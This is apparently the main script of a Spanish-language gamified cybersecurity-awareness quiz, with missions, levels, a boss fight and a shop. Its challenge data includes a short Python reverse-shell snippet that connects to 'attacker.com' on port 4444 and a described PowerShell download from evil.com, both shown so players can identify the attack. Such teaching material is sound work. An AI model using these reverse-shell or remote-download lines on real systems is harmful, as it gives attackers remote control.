// ============================================
// CYBERSECURITY ACADEMY - EPIC EDITION
// CONTROLADOR PRINCIPAL
// ============================================

// ========== SISTEMA DE PARTÍCULAS ==========
class ParticleSystem {
    constructor() {
        this.canvas = document.getElementById('particleCanvas');
        if (!this.canvas) return;
        this.ctx = this.canvas.getContext('2d');
        this.particles = [];
        this.init();
    }
    init() {
        this.resize();
        window.addEventListener('resize', () => this.resize());
        this.animate();
        this.spawnParticles();
    }
    resize() {
        this.canvas.width = window.innerWidth;
        this.canvas.height = window.innerHeight;
    }
    spawnParticles() {
        setInterval(() => {
            for (let i = 0; i < 3; i++) {
                this.particles.push({
                    x: Math.random() * this.canvas.width,
                    y: this.canvas.height + 10,
                    size: Math.random() * 3 + 1,
                    speedY: -Math.random() * 2 - 1,
                    speedX: (Math.random() - 0.5) * 1,
                    opacity: Math.random() * 0.5 + 0.2,
                    color: `rgba(0, ${Math.random() * 100 + 155}, 255, ${Math.random() * 0.5})`
                });
            }
        }, 200);
    }
    animate() {
        if (!this.ctx) return;
        this.ctx.clearRect(0, 0, this.canvas.width, this.canvas.height);
        for (let i = 0; i < this.particles.length; i++) {
            const p = this.particles[i];
            p.x += p.speedX;
            p.y += p.speedY;
            this.ctx.fillStyle = p.color;
            this.ctx.fillRect(p.x, p.y, p.size, p.size);
            if (p.y < -10 || p.x < -10 || p.x > this.canvas.width + 10) {
                this.particles.splice(i, 1);
                i--;
            }
        }
        requestAnimationFrame(() => this.animate());
    }
}

// ========== SISTEMA DE CONFETI ==========
class ConfettiSystem {
    constructor() {
        this.canvas = document.getElementById('confettiCanvas');
        if (!this.canvas) return;
        this.ctx = this.canvas.getContext('2d');
        this.particles = [];
        this.active = false;
        this.init();
    }
    init() {
        this.resize();
        window.addEventListener('resize', () => this.resize());
    }
    resize() {
        this.canvas.width = window.innerWidth;
        this.canvas.height = window.innerHeight;
    }
    burst() {
        this.active = true;
        this.particles = [];
        for (let i = 0; i < 150; i++) {
            this.particles.push({
                x: this.canvas.width / 2,
                y: this.canvas.height / 2,
                size: Math.random() * 6 + 2,
                speedX: (Math.random() - 0.5) * 15,
                speedY: (Math.random() - 0.5) * 15 - 8,
                gravity: 0.2,
                opacity: 1,
                color: `hsl(${Math.random() * 360}, 100%, 60%)`
            });
        }
        this.animate();
        setTimeout(() => { this.active = false; }, 3000);
    }
    animate() {
        if (!this.active && this.particles.length === 0) return;
        if (!this.ctx) return;
        this.ctx.clearRect(0, 0, this.canvas.width, this.canvas.height);
        for (let i = 0; i < this.particles.length; i++) {
            const p = this.particles[i];
            p.x += p.speedX;
            p.y += p.speedY;
            p.speedY += p.gravity;
            p.opacity -= 0.01;
            this.ctx.fillStyle = p.color;
            this.ctx.globalAlpha = p.opacity;
            this.ctx.fillRect(p.x, p.y, p.size, p.size);
            if (p.opacity <= 0 || p.y > this.canvas.height) {
                this.particles.splice(i, 1);
                i--;
            }
        }
        this.ctx.globalAlpha = 1;
        requestAnimationFrame(() => this.animate());
    }
}

// ========== ESTADO DEL JUGADOR ==========
let playerState = {
    completedModules: [],
    securityScore: 0,
    totalAttempts: 0,
    streak: 0,
    xp: 0,
    level: 1,
    coins: 0,
    bossHealth: 1000,
    bossDefeated: false,
    lastBossReset: Date.now(),
    unlockedAchievements: [],
    purchasedItems: [],
    lastDaily: null
};

let expertState = {
    unlocked: false,
    currentDifficulty: "easy",
    completedChallenges: { easy: [], medium: [], hard: [], expert: [] },
    expertScore: 0,
    expertLives: 3,
    expertStreak: 0,
    totalTime: 0,
    bossHealth: 5000,
    bossDefeated: false,
    currentChallenge: null,
    challengeTimer: null
};

// ========== DATOS ==========
const epicMissions = [
    { id: 1, name: "🛡️ INGENIERÍA SOCIAL", desc: "Identifica y neutraliza un ataque de suplantación", reward: { xp: 100, coins: 50 }, icon: "📞", question: "¿Qué haces cuando alguien te pide tu contraseña por teléfono?", options: ["Dar la contraseña", "Colgar y llamar al número oficial", "Preguntar más información"], correct: 1 },
    { id: 2, name: "🎣 PHISHING HUNTER", desc: "Caza el correo malicioso", reward: { xp: 120, coins: 60 }, icon: "📧", question: "¿Cuál de estos correos es legítimo?", options: ["banco@seguridad.com - Tu cuenta será bloqueada", "netflix@oficial.com - Confirmación de pago", "premios@ganador.com - Ganaste un iPhone"], correct: 1 },
    { id: 3, name: "🔓 FUERZA BRUTA", desc: "Descubre la contraseña más vulnerable", reward: { xp: 150, coins: 75 }, icon: "🔑", question: "¿Cuál es la contraseña MÁS débil?", options: ["MisGatos1990", "G3r0n1m0@2024", "x7#kL9$mP2"], correct: 0 },
    { id: 4, name: "⌨️ KEYLOGGER DETECTOR", desc: "Analiza logs", reward: { xp: 180, coins: 90 }, icon: "⌨️", question: "El keylogger capturó: u s e r @ p a s s 1 2 3 [ENTER]. ¿Cuál es la contraseña?", options: ["userpass123", "user@pass123", "password123"], correct: 1 },
    { id: 5, name: "🌊 PASSWORD SPRAYING", desc: "Detecta la contraseña más común", reward: { xp: 150, coins: 75 }, icon: "🌊", question: "¿Cuál es la contraseña MÁS común?", options: ["MiCasa2024", "Password123!", "GatoVolador42"], correct: 1 },
    { id: 6, name: "📱 2FA PROTECTOR", desc: "Defiende tu cuenta del SIM Swap", reward: { xp: 200, coins: 100 }, icon: "📱", question: "Alguien llama a tu operador pidiendo cambiar tu SIM. ¿Qué haces?", options: ["Dar mi información", "Colgar y llamar al número oficial", "Dar solo mi nombre"], correct: 1 },
    { id: 7, name: "🔄 CREDENTIAL STUFFING", desc: "Protege tus cuentas", reward: { xp: 180, coins: 90 }, icon: "🔄", question: "Se filtró una contraseña que usabas. ¿Qué debes hacer?", options: ["Cambiar solo esa", "Cambiar TODAS donde la usaste", "Esperar"], correct: 1 },
    { id: 8, name: "📖 DICCIONARIO ATTACK", desc: "Encuentra la palabra más peligrosa", reward: { xp: 150, coins: 75 }, icon: "📖", question: "¿Cuál es la MÁS vulnerable?", options: ["gatoVolador42!", "contraseña", "M1Cl4v3S3cr3t4"], correct: 1 },
    { id: 9, name: "🌐 MAN IN THE MIDDLE", desc: "Navega seguro", reward: { xp: 200, coins: 100 }, icon: "🌐", question: "Wi-Fi pública. ¿Qué es lo MÁS seguro?", options: ["Hacer compras", "Usar una VPN", "Revisar el correo"], correct: 1 },
    { id: 10, name: "🐛 MALWARE SCANNER", desc: "Identifica malware", reward: { xp: 220, coins: 110 }, icon: "🐛", question: "¿Qué archivo es malware?", options: ["factura_pdf.exe", "documento.pdf", "foto.jpg"], correct: 0 }
];

const epicAchievements = [
    { id: "first_blood", name: "PRIMER BLOOD", desc: "Completa tu primera misión", icon: "🎯", requirement: 1, type: "missions", reward: 50 },
    { id: "perfectionist", name: "PERFECCIONISTA", desc: "Completa todas las misiones", icon: "⭐", requirement: 10, type: "missions", reward: 200 },
    { id: "streak_master", name: "MAESTRO DE RACHA", desc: "Mantén racha de 5", icon: "🔥", requirement: 5, type: "streak", reward: 100 },
    { id: "boss_slayer", name: "ASESINO DE JEFES", desc: "Derrota al jefe final", icon: "🐉", requirement: 1, type: "boss", reward: 150 },
    { id: "millionaire", name: "CIBER MILLONARIO", desc: "Acumula 500 monedas", icon: "💰", requirement: 500, type: "coins", reward: 100 },
    { id: "legend", name: "LEYENDA VIVA", desc: "Alcanza nivel 10", icon: "🏆", requirement: 10, type: "level", reward: 300 }
];

const expertChallenges = {
    easy: [
        { id: 1, title: "🔍 IDENTIFICA EL ATAQUE", question: "Un atacante envía correos falsos. ¿Qué ataque es?", options: ["Malware", "Phishing", "Ransomware", "Keylogger"], correct: 1, reward: 50, type: "multiple" },
        { id: 2, title: "🛡️ MEJOR DEFENSA", question: "¿Mejor protección contra phishing?", options: ["Antivirus", "Firewall", "Verificar remitente", "Contraseña larga"], correct: 2, reward: 50, type: "multiple" },
        { id: 3, title: "🔑 CONTRASEÑA SEGURA", question: "¿Cuál es la más segura?", options: ["password123", "MiGato1990", "x7#kL9$mP2@qR", "12345678"], correct: 2, reward: 50, type: "multiple" }
    ],
    medium: [
        { id: 1, title: "⚡ FUERZA BRUTA", question: "¿Cómo se llama el ataque que prueba todas las combinaciones?", options: ["Diccionario", "Fuerza Bruta", "Spraying", "Phishing"], correct: 1, reward: 75, type: "multiple", timeLimit: 15 },
        { id: 2, title: "🔐 2FA BYPASS", question: "¿Forma MÁS segura de 2FA?", options: ["SMS", "Email", "App Autenticadora", "Pregunta secreta"], correct: 2, reward: 75, type: "multiple", timeLimit: 15 },
        { id: 3, title: "🔄 CREDENTIAL STUFFING", question: "¿Qué hacer si reutilizaste contraseña?", options: ["Cambiar solo esa", "Cambiar TODAS", "Esperar"], correct: 1, reward: 75, type: "multiple", timeLimit: 15 }
    ],
    hard: [
        { id: 1, title: "💻 ANÁLISIS DE CÓDIGO", question: "Analiza el código. ¿Qué tipo de ataque?", code: "import socket\nimport os\ns = socket.socket()\ns.connect(('attacker.com', 4444))", codeQuestion: "¿Qué tipo de ataque?", options: ["Keylogger", "Reverse Shell", "Ransomware", "Gusano"], correct: 1, reward: 100, type: "code" },
        { id: 2, title: "🌐 MITM", question: "En Wi-Fi pública, ¿qué herramienta usa un atacante?", options: ["Wireshark", "Nmap", "Metasploit", "John"], correct: 0, reward: 100, type: "multiple" },
        { id: 3, title: "🔐 CRIPTOGRAFÍA", question: "¿Cifrado más seguro actual?", options: ["MD5", "SHA-1", "AES-256", "DES"], correct: 2, reward: 100, type: "multiple" }
    ],
    expert: [
        { id: 1, title: "💀 ANÁLISIS FORENSE", question: "Log: 'User=admin, Attempts=150'. ¿Qué ataque?", options: ["Fuerza Bruta", "DoS", "Phishing", "SQL"], correct: 0, reward: 150, type: "multiple", timeLimit: 10 },
        { id: 2, title: "🔬 MALWARE", question: "PowerShell: Invoke-WebRequest a evil.com. ¿Qué hace?", options: ["Descarga malware", "Elimina archivos", "Cifra datos", "Roba contraseñas"], correct: 0, reward: 150, type: "code", timeLimit: 20 },
        { id: 3, title: "🧠 RAZONAMIENTO", question: "Server1: 404, Server2: SSH fallidas, Server3: puerto 22 abierto. ¿Cuál es más vulnerable?", options: ["Server1", "Server2", "Server3", "Ninguno"], correct: 2, reward: 150, type: "multiple", timeLimit: 15 }
    ]
};

const levelRequirements = [0, 100, 250, 450, 700, 1000, 1350, 1750, 2200, 2700, 3300];
const levelTitles = ["CADETE DIGITAL", "GUARDIÁN NOVATO", "DEFENSOR CERTIFICADO", "GUARDIÁN ÉLITE", "MAESTRO DE LA RED", "SEÑOR DE LA CIBERSEGURIDAD", "ARQUITECTO DE DEFENSAS", "GUARDIÁN SUPREMO", "LEYENDA VIVA", "DIOS DIGITAL"];

// ========== FUNCIONES PRINCIPALES ==========
let confettiSystem;

function addXP(amount) {
    playerState.xp += amount;
    updateLevel();
    updateUI();
    saveProgress();
}

function updateLevel() {
    let newLevel = 1;
    for (let i = levelRequirements.length - 1; i >= 0; i--) {
        if (playerState.xp >= levelRequirements[i]) { newLevel = i + 1; break; }
    }
    if (newLevel > playerState.level) {
        const levelUpCount = newLevel - playerState.level;
        playerState.level = newLevel;
        playerState.coins += levelUpCount * 100;
        showNotification(`⚡ ¡SUBIDA DE NIVEL! Nivel ${playerState.level}`, 'success');
        if (confettiSystem) confettiSystem.burst();
        checkAchievements();
    }
    playerState.level = newLevel;
    const currentXP = playerState.xp - (levelRequirements[playerState.level - 1] || 0);
    const nextXP = (levelRequirements[playerState.level] || levelRequirements[levelRequirements.length - 1]) - (levelRequirements[playerState.level - 1] || 0);
    const percent = nextXP > 0 ? (currentXP / nextXP) * 100 : 100;
    document.getElementById('currentXP') && (document.getElementById('currentXP').textContent = currentXP);
    document.getElementById('nextLevelXP') && (document.getElementById('nextLevelXP').textContent = nextXP);
    document.getElementById('xpPercent') && (document.getElementById('xpPercent').textContent = Math.floor(percent) + '%');
    document.getElementById('xpFillEpic') && (document.getElementById('xpFillEpic').style.width = percent + '%');
    document.getElementById('playerLevel') && (document.getElementById('playerLevel').textContent = playerState.level);
    const titleIndex = Math.min(playerState.level - 1, levelTitles.length - 1);
    document.getElementById('levelTitle') && (document.getElementById('levelTitle').textContent = levelTitles[titleIndex]);
}

function saveProgress() {
    localStorage.setItem('cyberEpicSave', JSON.stringify({ ...playerState, expertState }));
}

function loadProgress() {
    const saved = localStorage.getItem('cyberEpicSave');
    if (saved) {
        try {
            const data = JSON.parse(saved);
            Object.assign(playerState, data);
            if (data.expertState) Object.assign(expertState, data.expertState);
            updateLevel();
        } catch(e) {}
    }
}

function showNotification(message, type = 'success') {
    const container = document.getElementById('notificationContainer');
    if (!container) return;
    const notification = document.createElement('div');
    notification.className = 'notification-epic';
    notification.innerHTML = message;
    container.appendChild(notification);
    setTimeout(() => notification.remove(), 3000);
}

function updateUI() {
    document.getElementById('modulesCompleted') && (document.getElementById('modulesCompleted').textContent = playerState.completedModules.length);
    document.getElementById('securityScore') && (document.getElementById('securityScore').textContent = Math.floor(playerState.securityScore));
    document.getElementById('streakCount') && (document.getElementById('streakCount').textContent = playerState.streak);
    document.getElementById('xpPoints') && (document.getElementById('xpPoints').textContent = playerState.xp);
    document.getElementById('coins') && (document.getElementById('coins').textContent = playerState.coins);
    const fireLevel = Math.min(playerState.streak, 10);
    document.getElementById('streakFire') && (document.getElementById('streakFire').textContent = '🔥'.repeat(fireLevel) + '░'.repeat(10 - fireLevel));
    const scorePercent = Math.min((playerState.securityScore / 1000) * 100, 100);
    document.getElementById('scoreFill') && (document.getElementById('scoreFill').style.width = scorePercent + '%');
    const modulesPercent = (playerState.completedModules.length / 10) * 100;
    document.getElementById('modulesProgressFill') && (document.getElementById('modulesProgressFill').style.width = modulesPercent + '%');
    let rank = "RECLUTA";
    if (playerState.securityScore >= 800) rank = "LEYENDA";
    else if (playerState.securityScore >= 600) rank = "GUARDIÁN SUPREMO";
    else if (playerState.securityScore >= 400) rank = "MAESTRO";
    else if (playerState.securityScore >= 200) rank = "DEFENSOR";
    else if (playerState.securityScore >= 100) rank = "GUARDIÁN";
    document.getElementById('studentRank') && (document.getElementById('studentRank').textContent = rank);
}

// ========== MISIONES ==========
function setupMissionMap() {
    const container = document.getElementById('missionPath');
    if (!container) return;
    container.innerHTML = '';
    epicMissions.forEach((mission, index) => {
        const isCompleted = playerState.completedModules.includes(mission.id);
        let isLocked = index > 0 && !playerState.completedModules.includes(epicMissions[index - 1].id);
        const missionNode = document.createElement('div');
        missionNode.className = `mission-node ${isCompleted ? 'completed' : ''} ${isLocked ? 'locked' : 'available'}`;
        missionNode.innerHTML = `
            <div class="mission-icon">${mission.icon}</div>
            <div class="mission-info"><div class="mission-name">${mission.name}</div><div class="mission-desc">${mission.desc}</div><div class="mission-reward">🏆 +${mission.reward.xp} XP | 💰 +${mission.reward.coins}</div></div>
            <div class="mission-status">${isCompleted ? '✅' : (isLocked ? '🔒' : '🎯')}</div>
            <button class="mission-btn" data-mission="${mission.id}" ${isCompleted || isLocked ? 'disabled' : ''}>${isCompleted ? 'COMPLETADA' : (isLocked ? 'BLOQUEADA' : 'INICIAR')}</button>
        `;
        const btn = missionNode.querySelector('.mission-btn');
        if (btn && !isCompleted && !isLocked) btn.addEventListener('click', () => startMission(mission.id));
        container.appendChild(missionNode);
    });
}

let currentMissionModal = null;

function startMission(missionId) {
    const mission = epicMissions.find(m => m.id === missionId);
    if (!mission || playerState.completedModules.includes(missionId)) return;
    const modal = document.createElement('div');
    modal.className = 'challenge-modal';
    modal.style.cssText = 'position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.95);backdrop-filter:blur(15px);z-index:10000;display:flex;justify-content:center;align-items:center';
    modal.innerHTML = `<div class="challenge-modal-content" style="max-width:500px;"><div class="challenge-header"><span class="challenge-icon">${mission.icon}</span><h3>${mission.name}</h3></div><div class="challenge-body"><p><strong>${mission.question}</strong></p><div class="challenge-options">${mission.options.map((opt, idx) => `<button class="challenge-option" data-option="${idx}">${opt}</button>`).join('')}</div><div id="missionFeedback" class="challenge-feedback"></div></div><div class="challenge-footer"><button id="submitMission" class="challenge-submit-btn">RESPONDER</button><button id="cancelMission" class="challenge-cancel-btn">CANCELAR</button></div></div>`;
    document.body.appendChild(modal);
    currentMissionModal = modal;
    let selectedOption = null;
    modal.querySelectorAll('.challenge-option').forEach(opt => opt.addEventListener('click', () => { modal.querySelectorAll('.challenge-option').forEach(o => o.classList.remove('selected')); opt.classList.add('selected'); selectedOption = parseInt(opt.dataset.option); }));
    modal.querySelector('#submitMission').addEventListener('click', () => {
        if (selectedOption === undefined) { modal.querySelector('#missionFeedback').innerHTML = '<div class="error-message">❌ Selecciona una respuesta.</div>'; return; }
        if (selectedOption === mission.correct) {
            modal.querySelector('#missionFeedback').innerHTML = '<div class="success-message">✅ ¡CORRECTO!</div>';
            playerState.completedModules.push(missionId);
            playerState.securityScore += 100;
            playerState.totalAttempts++;
            playerState.streak++;
            playerState.coins += mission.reward.coins;
            addXP(mission.reward.xp);
            updateUI();
            setupMissionMap();
            saveProgress();
            checkAchievements();
            showNotification(`🎉 Misión completada: ${mission.name}`, 'success');
            if (confettiSystem) confettiSystem.burst();
            setTimeout(() => modal.remove(), 1000);
        } else {
            modal.querySelector('#missionFeedback').innerHTML = `<div class="error-message">❌ INCORRECTO. Respuesta: ${mission.options[mission.correct]}</div>`;
            playerState.streak = 0;
            updateUI();
        }
    });
    modal.querySelector('#cancelMission').addEventListener('click', () => modal.remove());
}

// ========== JEFE SEMANAL ==========
function setupBossArena() {
    document.getElementById('attackBossBtn')?.addEventListener('click', attackBoss);
    updateBossUI();
}

function checkBossReset() {
    const weekInMs = 7 * 24 * 60 * 60 * 1000;
    if (Date.now() - playerState.lastBossReset > weekInMs || playerState.bossDefeated) {
        playerState.bossHealth = 1000;
        playerState.bossDefeated = false;
        playerState.lastBossReset = Date.now();
        const bossNames = ['PHISHY EL DEVORADOR', 'MALWARE REX', 'RANSOMWARE GIGANTE'];
        document.getElementById('bossName') && (document.getElementById('bossName').textContent = bossNames[Math.floor(Math.random() * bossNames.length)]);
        document.getElementById('bossArena') && (document.getElementById('bossArena').style.display = 'block');
    }
    updateBossUI();
}

function attackBoss() {
    if (playerState.bossDefeated || playerState.bossHealth <= 0) { showNotification('Jefe ya derrotado esta semana', 'warning'); return; }
    const damage = Math.floor(Math.random() * 80) + 25 + Math.floor(playerState.level * 2);
    playerState.bossHealth -= damage;
    addXP(10);
    showNotification(`⚔️ Daño: ${damage} al jefe! +10 XP`, 'success');
    updateUI();
    updateBossUI();
    if (playerState.bossHealth <= 0) {
        playerState.bossDefeated = true;
        playerState.coins += 200;
        addXP(500);
        showNotification(`🎉 ¡JEFE DERROTADO! +500 XP, +200 COINS`, 'success');
        if (confettiSystem) confettiSystem.burst();
        checkAchievements();
    }
    saveProgress();
}

function updateBossUI() {
    const percent = Math.max(0, (playerState.bossHealth / 1000) * 100);
    document.getElementById('bossHealthFill') && (document.getElementById('bossHealthFill').style.width = percent + '%');
    document.getElementById('bossHealth') && (document.getElementById('bossHealth').textContent = Math.max(0, playerState.bossHealth));
    if (playerState.bossDefeated || playerState.bossHealth <= 0) document.getElementById('bossArena') && (document.getElementById('bossArena').style.display = 'none');
}

// ========== LOGROS Y TIENDA ==========
function setupAchievements() {
    const container = document.getElementById('achievementsGrid');
    if (!container) return;
    container.innerHTML = '';
    epicAchievements.forEach(ach => {
        const unlocked = playerState.unlockedAchievements.includes(ach.id);
        container.innerHTML += `<div class="achievement-card ${unlocked ? 'unlocked' : ''}"><div class="achievement-icon">${ach.icon}</div><div class="achievement-name">${ach.name}</div><div class="achievement-desc">${ach.desc}</div><div class="achievement-reward">🏆 +${ach.reward} coins</div><div class="achievement-status">${unlocked ? '✓ DESBLOQUEADO' : '🔒 BLOQUEADO'}</div></div>`;
    });
}

function checkAchievements() {
    epicAchievements.forEach(ach => {
        if (playerState.unlockedAchievements.includes(ach.id)) return;
        let achieved = false;
        if (ach.type === 'missions') achieved = playerState.completedModules.length >= ach.requirement;
        else if (ach.type === 'streak') achieved = playerState.streak >= ach.requirement;
        else if (ach.type === 'boss') achieved = playerState.bossDefeated;
        else if (ach.type === 'coins') achieved = playerState.coins >= ach.requirement;
        else if (ach.type === 'level') achieved = playerState.level >= ach.requirement;
        if (achieved) {
            playerState.unlockedAchievements.push(ach.id);
            playerState.coins += ach.reward;
            showNotification(`🏅 ¡LOGRO! ${ach.name} +${ach.reward} coins`, 'success');
            setupAchievements();
            updateUI();
            saveProgress();
        }
    });
}

function setupShop() {
    const container = document.getElementById('shopGrid');
    if (!container) return;
    const shopItems = [
        { id: 'double_xp', name: 'DOBLE XP', desc: 'Duplica XP por 24h', icon: '⚡', cost: 100 },
        { id: 'streak_protector', name: 'PROTECTOR RACHA', desc: 'Protege racha', icon: '🛡️', cost: 150 },
        { id: 'instant_revive', name: 'REVIVE', desc: 'Recupera 500 XP', icon: '💫', cost: 200 }
    ];
    container.innerHTML = '';
    shopItems.forEach(item => {
        const purchased = playerState.purchasedItems.includes(item.id);
        container.innerHTML += `<div class="shop-item"><div class="achievement-icon">${item.icon}</div><div class="achievement-name">${item.name}</div><div class="achievement-desc">${item.desc}</div><div class="item-cost">💰 ${item.cost} COINS</div><button class="buy-btn" ${purchased ? 'disabled' : ''} data-item="${item.id}">${purchased ? 'COMPRADO' : 'COMPRAR'}</button></div>`;
    });
    document.querySelectorAll('.buy-btn').forEach(btn => {
        if (!btn.disabled) btn.addEventListener('click', () => buyItem(btn.dataset.item, parseInt(btn.parentElement.querySelector('.item-cost').textContent.match(/\d+/)[0])));
    });
}

function buyItem(itemId, cost) {
    if (playerState.coins < cost) { showNotification('💰 Monedas insuficientes', 'error'); return; }
    playerState.coins -= cost;
    playerState.purchasedItems.push(itemId);
    showNotification(`🛒 ¡Comprado! Mejora activada`, 'success');
    updateUI();
    setupShop();
    saveProgress();
}

// ========== MODO EXPERTO ==========
function checkExpertModeUnlock() {
    const completed = playerState.completedModules.length;
    const section = document.getElementById('difficultySection');
    const badge = document.getElementById('difficultyUnlockBadge');
    if (section) {
        if (completed >= 10) {
            expertState.unlocked = true;
            section.style.display = 'block';
            if (badge) { badge.innerHTML = '✅ MODO EXPERTO DESBLOQUEADO ✅'; badge.style.background = 'rgba(0, 255, 255, 0.2)'; }
        } else {
            section.style.display = 'block';
            if (badge) badge.innerHTML = `🔒 DESBLOQUEA EL MODO EXPERTO (${completed}/10 misiones) 🔒`;
        }
    }
    updateDifficultyButtons();
}

function updateDifficultyButtons() {
    const completed = playerState.completedModules.length;
    const req = { easy: 2, medium: 5, hard: 8, expert: 10 };
    ['easy', 'medium', 'hard', 'expert'].forEach(diff => {
        const btn = document.querySelector(`.difficulty-btn[data-difficulty="${diff}"]`);
        if (!btn) return;
        if (completed >= req[diff]) {
            btn.disabled = false;
            btn.innerHTML = `<span class="difficulty-icon">${diff === 'easy' ? '🌱' : diff === 'medium' ? '⚡' : diff === 'hard' ? '🔥' : '💀'}</span><span class="difficulty-name">${diff.toUpperCase()}</span><span class="difficulty-req">${expertState.completedChallenges[diff].length}/${expertChallenges[diff].length}</span>`;
        } else { btn.disabled = true; }
    });
}

function loadChallengesByDifficulty() {
    ['easy', 'medium', 'hard', 'expert'].forEach(diff => {
        const container = document.getElementById(`${diff}ChallengesList`);
        if (!container) return;
        container.innerHTML = '';
        expertChallenges[diff].forEach(ch => {
            const isCompleted = expertState.completedChallenges[diff].includes(ch.id);
            container.innerHTML += `<div class="challenge-card ${isCompleted ? 'completed' : ''}"><div class="challenge-card-icon">${ch.type === 'code' ? '💻' : '📝'}</div><div class="challenge-card-info"><div class="challenge-card-title">${ch.title}</div><div class="challenge-card-desc">${ch.question.substring(0, 50)}...</div><div class="challenge-card-reward">🏆 +${ch.reward} XP</div>${ch.timeLimit ? `<div class="challenge-card-timer">⏱️ ${ch.timeLimit}s</div>` : ''}</div><button class="challenge-start-btn" data-diff="${diff}" data-id="${ch.id}" ${isCompleted ? 'disabled' : ''}>${isCompleted ? '✅' : '🎯'}</button></div>`;
        });
        container.querySelectorAll('.challenge-start-btn:not([disabled])').forEach(btn => btn.addEventListener('click', () => startChallenge(btn.dataset.diff, parseInt(btn.dataset.id))));
    });
}

function startChallenge(diff, id) {
    const challenge = expertChallenges[diff].find(c => c.id === id);
    if (!challenge) return;
    const modal = document.getElementById('challengeModal');
    document.getElementById('challengeIcon').textContent = challenge.type === 'code' ? '💻' : '⚡';
    document.getElementById('challengeTitle').textContent = challenge.title;
    document.getElementById('challengeQuestion').textContent = challenge.question;
    const optsDiv = document.getElementById('challengeOptions');
    optsDiv.innerHTML = '';
    challenge.options.forEach((opt, idx) => { const btn = document.createElement('button'); btn.className = 'challenge-option'; btn.textContent = opt; btn.dataset.idx = idx; btn.onclick = () => { optsDiv.querySelectorAll('.challenge-option').forEach(b => b.classList.remove('selected')); btn.classList.add('selected'); }; optsDiv.appendChild(btn); });
    const codeArea = document.getElementById('challengeCodeArea');
    if (challenge.type === 'code' && challenge.code) {
        codeArea.style.display = 'block';
        document.getElementById('maliciousCode').textContent = challenge.code;
        document.getElementById('codeQuestion').textContent = challenge.codeQuestion;
    } else codeArea.style.display = 'none';
    const timerDiv = document.getElementById('challengeTimer');
    if (challenge.timeLimit) {
        timerDiv.style.display = 'block';
        let timeLeft = challenge.timeLimit;
        timerDiv.textContent = `⏱️ ${timeLeft}s`;
        if (expertState.challengeTimer) clearInterval(expertState.challengeTimer);
        expertState.challengeTimer = setInterval(() => { timeLeft--; timerDiv.textContent = `⏱️ ${timeLeft}s`; if (timeLeft <= 0) { clearInterval(expertState.challengeTimer); document.getElementById('challengeFeedback').innerHTML = '<div class="error-message">⏰ TIEMPO AGOTADO</div>'; setTimeout(() => modal.style.display = 'none', 1500); } }, 1000);
    } else timerDiv.style.display = 'none';
    modal.style.display = 'flex';
    const submitBtn = document.getElementById('submitChallenge');
    const newSubmit = submitBtn.cloneNode(true);
    submitBtn.parentNode.replaceChild(newSubmit, submitBtn);
    newSubmit.onclick = () => {
        const selected = optsDiv.querySelector('.challenge-option.selected');
        if (!selected) { document.getElementById('challengeFeedback').innerHTML = '<div class="error-message">❌ Selecciona una respuesta</div>'; return; }
        const isCorrect = parseInt(selected.dataset.idx) === challenge.correct;
        if (isCorrect) {
            document.getElementById('challengeFeedback').innerHTML = '<div class="success-message">✅ CORRECTO!</div>';
            expertState.completedChallenges[diff].push(challenge.id);
            expertState.expertScore += challenge.reward;
            updateDifficultyButtons();
            loadChallengesByDifficulty();
            saveProgress();
            setTimeout(() => modal.style.display = 'none', 1000);
        } else {
            document.getElementById('challengeFeedback').innerHTML = `<div class="error-message">❌ INCORRECTO. Respuesta: ${challenge.options[challenge.correct]}</div>`;
        }
    };
    document.getElementById('cancelChallenge').onclick = () => { if (expertState.challengeTimer) clearInterval(expertState.challengeTimer); modal.style.display = 'none'; };
}

// ========== EVENTOS GENERALES ==========
function setupEventListeners() {
    document.getElementById('resetBtn')?.addEventListener('click', () => { if (confirm('¿REINICIAR TODO?')) { localStorage.clear(); location.reload(); } });
    document.getElementById('unlockAllBtn')?.addEventListener('click', () => { if (confirm('¿DESBLOQUEAR TODO?')) { epicMissions.forEach(m => { if (!playerState.completedModules.includes(m.id)) { playerState.completedModules.push(m.id); playerState.securityScore += 100; addXP(m.reward.xp); playerState.coins += m.reward.coins; } }); updateUI(); setupMissionMap(); saveProgress(); if (confettiSystem) confettiSystem.burst(); } });
    document.getElementById('resetMissionsBtn')?.addEventListener('click', () => { if (confirm('¿REINICIAR MISIONES?')) { playerState.completedModules = []; playerState.securityScore = Math.floor(playerState.securityScore / 2); updateUI(); setupMissionMap(); saveProgress(); } });
    document.querySelector('.achievements-header')?.addEventListener('click', () => document.querySelector('.achievements-showcase').classList.toggle('open'));
    document.querySelector('.shop-header')?.addEventListener('click', () => document.querySelector('.shop-showcase').classList.toggle('open'));
    document.querySelectorAll('.difficulty-btn').forEach(btn => btn.addEventListener('click', () => { const diff = btn.dataset.difficulty; document.querySelectorAll('.challenge-group').forEach(g => g.style.display = g.dataset.difficulty === diff ? 'block' : 'none'); }));
    document.getElementById('closeEpicModal')?.addEventListener('click', () => document.getElementById('epicModal').style.display = 'none');
}

function closeModal() { document.getElementById('lessonModal').style.display = 'none'; }

// ========== INICIALIZACIÓN ==========
let particleSystem;

document.addEventListener('DOMContentLoaded', () => {
    particleSystem = new ParticleSystem();
    confettiSystem = new ConfettiSystem();
    loadProgress();
    setupMissionMap();
    setupBossArena();
    setupAchievements();
    setupShop();
    setupEventListeners();
    updateUI();
    checkBossReset();
    checkExpertModeUnlock();
    loadChallengesByDifficulty();
    showNotification('⚡ SISTEMA ACTIVADO | BIENVENIDO, GUARDIÁN', 'success');
});

window.closeModal = closeModal;